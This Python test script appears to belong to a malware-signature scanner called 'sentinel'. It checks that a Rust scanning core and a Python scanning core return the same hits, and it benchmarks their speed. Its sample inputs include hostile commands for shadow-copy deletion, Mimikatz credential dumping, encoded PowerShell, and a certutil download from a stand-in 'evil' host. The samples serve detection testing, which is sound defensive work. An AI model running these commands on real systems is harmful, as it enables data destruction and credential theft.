"""Test d'équivalence cœur Rust vs Python + benchmark."""
import sys
import time
from pathlib import Path

sys.path.insert(0, str(Path(__file__).resolve().parent.parent))
from sentinel.rustcore import RustCore
from sentinel.signatures import SignatureDB

rc = RustCore.get()
print("core Rust disponible:", rc.available)
db = SignatureDB()
subs = [(r.name, r.pattern, r.case_insensitive) for r in db.string_rules if r.type == "substring"]
print("règles littérales:", len(subs), "| init:", rc.init_rules(subs))

samples = [
    b"hello world nothing here",
    b"powershell -enc AAAA vssadmin delete shadows /all",
    b"Invoke-Mimikatz sekurlsa::logonpasswords",
    b"VSSADMIN DELETE SHADOWS",
    b"x" * 100000 + b"certutil -urlcache -f http://evil",
]
ok = True
for s in samples:
    rust_hits = set(rc.scan(s))
    py_hits = {r.name for r in db.scan_text(s.decode("utf-8", "replace")) if r.type == "substring"}
    same = rust_hits == py_hits
    ok = ok and same
    print("equivalent:", same, "|", sorted(rust_hits)[:3])
print("ENTROPIE (bloc 0..255 x100, attendu ~8):", round(rc.entropy(bytes(range(256)) * 100), 2))

texts = [(b"lorem ipsum dolor sit amet " * 2000) for _ in range(300)]
t0 = time.time()
for t in texts:
    rc.scan(t)
tr = time.time() - t0
t0 = time.time()
for t in texts:
    db.scan_text(t.decode("utf-8", "replace"))
tp = time.time() - t0
print(f"benchmark 300x50Ko -> Rust: {tr:.3f}s | Python: {tp:.3f}s | x{tp/tr:.1f}")
print("TOUT EQUIVALENT:", ok)
sys.exit(0 if ok and rc.available else 1)
